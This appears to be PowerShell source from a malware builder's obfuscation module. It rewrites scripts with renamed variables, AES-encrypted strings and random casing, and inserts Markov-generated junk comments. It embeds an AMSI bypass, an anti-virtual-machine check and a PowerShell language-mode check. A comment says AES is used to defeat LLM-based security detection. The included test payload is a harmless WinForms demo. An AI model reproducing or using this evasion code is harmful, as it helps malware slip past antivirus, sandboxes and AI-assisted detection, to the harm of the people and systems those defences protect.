# -reduce: reduces size for things like the downloader shortcut script
function obfuscate($ps,[switch]$reduce) {
	$ps = $decryptor_func + $ps
	$ps = renamevar $ps $reduce.IsPresent
	$decr_func, $ps = ($ps -split "<decryptor_func_end>")
	$ps = repltoken $ps 'Number' 'arithmetic $token.Content'
	$ps = repltoken $ps 'Type' '"`$([type]''$($token.Content.Trim("[]"))'')"'
	$ps = repltoken $ps 'Member' '"''$($token.Content)''"'
	$ps = repltoken $ps 'Command' '"&''$($token.Content)''"'
	$ps = repltoken $ps 'CommandArgument' '"''$($token.Content)''"'
	$ps = repltoken $ps 'Keyword' 'randcase $token.Content'
	$ps = repltoken $ps 'String' 'aes $token.Content; if ($len) {$len -= 2}'
	$ps = $decr_func + $ps
	if (!($reduce -or $nocom)) {
		$st = [Diagnostics.ProcessStartInfo]::new("python", "$pwd\markov_py\markov.py")
		$st.RedirectStandardInput = $true
		$st.RedirectStandardOutput = $true
		$st.UseShellExecute = $false
		$st.CreateNoWindow = $true
		$global:p = [Diagnostics.Process]::Start($st)
		$ps = addcomments $ps
		$p.StandardInput.WriteLine()
	}
	return $ps
}
function encapsulate($val) {
	$n = Get-Random 3
	for ($i = 0; $i -le $n; $i++) {
		$val = Get-Random ("`$($val)", "($val)")
	}
	return $val
}
function addcomments($ps) {
	$d = ";"
	$t = "<#{0}#>"
	if ($ps.contains("`n")) {
		$d = "`n"
		$t = "`n# {0}"
	}
	$script = $ps -split $d
	for ($i = 0; $i -lt $script.length; $i++) {
		$temp = ''
		$num = Get-Random 4
		for ($j = 0; $j -lt $num; $j++) {
			$null = $p.StandardInput.WriteLine("gen")
			$temp += $t -f ($p.StandardOutput.ReadLine() -replace '[''"#\{\}]' -replace ' +', ' ')
		}
		$script[$i] += " $temp"
	}
	return $script -join $d
}

function randcase($text) {return -join ($text -split "" | % {if (Get-Random 2) {$_.ToUpper()} else {$_.ToLower()}})}
function randstring {foreach($ewf in (1..(Get-Random (10..50)))){[string]$string += [char](Get-Random ((48..57) + (65..90) + (97..122)))};return $string}
$decryptor_name=randstring
$resolver_name=randstring
$autorun_name=randstring
$global:rand=randstring
function renamevar($ps, $short) {
	if ($short) {$x = ''}
	$builtin = '$?', '$^', '$_', '$args', '$ConfirmPreference', '$ConsoleFileName', '$DebugPreference', '$ErrorActionPreference', '$ErrorView', '$FormatEnumerationLimit', '$HOME', '$InformationPreference', '$input', '$LASTEXITCODE', '$Matches', '$MaximumAliasCount', '$MaximumDriveCount', '$MaximumErrorCount', '$MaximumFunctionCount', '$MaximumHistoryCount', '$MaximumVariableCount', '$MyInvocation', '$NestedPromptLevel', '$null', '$OutputEncoding', '$PROFILE', '$ProgressPreference', '$PSBoundParameters', '$PSCommandPath', '$PSCulture', '$PSDefaultParameterValues', '$PSEmailServer', '$PSScriptRoot', '$PSSessionApplicationName', '$PSSessionConfigurationName', '$PSSessionOption', '$PSUICulture', '$PWD', '$StackTrace', '$VerbosePreference', '$WarningPreference', '$WhatIfPreference', '$Position', '$Ocpffset', '$MarshalAs', '$DllName', '$FunctionName', '$EntryPoint', '$ReturnType', '$ParameterTypes', '$NativeCallingConvention', '$Charset', '$SetLastError', '$Module', '$Namespace'
	$const = '$Error', '$ExecutionContext', '$false', '$Host', '$PID', '$PSEdition', '$PSHOME', '$PSVersionTable', '$ShellId', '$true'
	$vars = [regex]::Matches($ps, '(?<!\w)\$(?!(?:global|local|private|script|using|workflow|alias|env|function|variable):)\w+').Value | ? {$_ -notin $builtin} | select -u
	foreach ($var in $vars) {
		$new = "`$((gv $($var.SubString(1))).Value)"
		if ($var -notin $const) {
			$length = if ($short) {1} else {Get-Random (1..25)}
			for ($i = 0; $i -lt $length; $i++) {
				[string]$x += [char](Get-Random ((48..57) + (65..90) + (97..122)))
			}
			$new = "`$$x"
		}
		$ps = $ps -replace "\$var\b", $new
	}
	return $ps
}
# using AES instead of XOR and/or other obfuscation methods is an anti LLM/AI trick, because for some reason LLMs are very bad at decrypting AES
# the reason i care about this is a lot of security products now partially rely on LLMs for detections, and this helps cripple that
function aes($x) {
	$x=[Text.Encoding]::UTF8.GetBytes($x)
	$aes = [Security.Cryptography.AES]::Create()
	$key = $aes.Key
	$iv = $aes.IV
	$encryptor = $aes.CreateEncryptor()
	return (encapsulate "$decryptor_name `"$([Convert]::ToBase64String(($encryptor.TransformFinalBlock($x, 0, $x.length))))`" ($($key-join',')) ($($iv-join','))")
}
# decryption function doubles up as the decryptor for encrypted payloads
$decryptor_func=randcase ('function ' + $decryptor_name + '($x,$k,$i,$b) {if (!$b) {$x=[Convert]::FromBase64String($x)};$aes = [Security.Cryptography.Aes]::Create();$aes.Key=$k;$aes.IV=$i;$decryptor = $aes.CreateDecryptor();$bytes=$decryptor.TransformFinalBlock($x, 0, $x.length);if (!$b) {$bytes=[Text.Encoding]::UTF8.GetString($bytes)};return $bytes}<decryptor_func_end>')
# disables AMSI (AntiMalware Scan Interface)
$amsi=';[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed",40).SetValue($'+$rand+',$true)'
# for security reasons, a lot of hypervisors wont expose much info in the SMBIOS tables, 
# so i guess instead of making up garbage info to provide for the WMI classes associated with the SMBIOS tables,
# querying those classes will just return null instead of returning literally anything like it would on a real machine
$wmiq=Get-Random ("win32_portconnector","cim_memory","cim_physicalconnector","cim_slot","win32_smbiosmemory","win32_memoryarray","win32_memorydevice","win32_physicalmemory","win32_cachememory","win32_systemslot","win32_physicalmemoryarray","win32_memorydevicearray","cim_cachememory","cim_physicalmemory","win32_memoryarraylocation","win32_memorydevicelocation","cim_associatedmemory","cim_associatedprocessormemory","win32_associatedprocessormemory","cim_chip","cim_packagedcomponent","win32_physicalmemorylocation","cim_container")
$anti_vm="`nif (!(gcim $wmiq)) {`n`t[Environment]::FailFast('Error: virtual machine detected')`n}"
# Language Mode is a feature that allows advanced security software (eg. WDAC enforcement or AppLocker) to lock down PowerShell and restrict what it can do to a certain degree
# this checks the PowerShell Language Mode, ensuring it is "FullLanguage" before continuing
$lang_verify="`nif (`$ExecutionContext.SessionState.LanguageMode -ne 'FullLanguage') {`n`t[Environment]::FailFast('Error: unsupported language mode')`n}"

function arithmetic($val) {
	$ops = ("-","+"),("/","*"),("-bxor","-bxor")
	if ($val -eq 0) {
		$ops = $ops[0,2]
	}
	$op, $inv = (Get-Random $ops)
	$num = Get-Random
	$val = iex "$val$inv$num"
	return (encapsulate "'$val' $op '$num'")
}
function repltoken($ps,$filter,$exp) {
	$tokens = [Management.Automation.PSParser]::Tokenize($ps,[ref]$null) | ? {$_.Type -eq $filter}
	$len = 0
	foreach ($token in $tokens) {
		$repl = $(iex $exp)
		$ps = $ps.Substring(0, $len + $token.Start) + $repl + $ps.Substring($len + $token.Start + $token.Length)
		$len += $repl.length - $token.Content.length
	}
	return $ps
}

# test script for the compiler, attachment handler and obfuscator
$test = '
Add-Type -A System.Windows.Forms, System.Drawing
$form = [Windows.Forms.Form]::new()
$form.Text = "PowerShell WinForms Demo"
$form.Size = [Drawing.Size]::new(400,200)
$form.StartPosition = 1
$label = [Windows.Forms.Label]::new()
$label.Location = [Drawing.Point]::new(20,20)
$label.Size = [Drawing.Size]::new(100,20)
$label.Text = "Enter your name:"
$form.Controls.Add($label)
$textBox = [Windows.Forms.TextBox]::new()
$textBox.Location = [Drawing.Point]::new(20,50)
$textBox.Size = [Drawing.Size]::new(250,20)
$form.Controls.Add($textBox)
$button = [Windows.Forms.Button]::new()
$button.Location = [Drawing.Point]::new(20,90)
$button.Size = [Drawing.Size]::new(100,30)
$button.Text = "Submit"
$button.Add_Click({[Windows.Forms.MessageBox]::Show("Hello, "+$textBox.Text+"!","Greeting","OK",64)})
$form.Controls.Add($button)
$null = $form.ShowDialog()'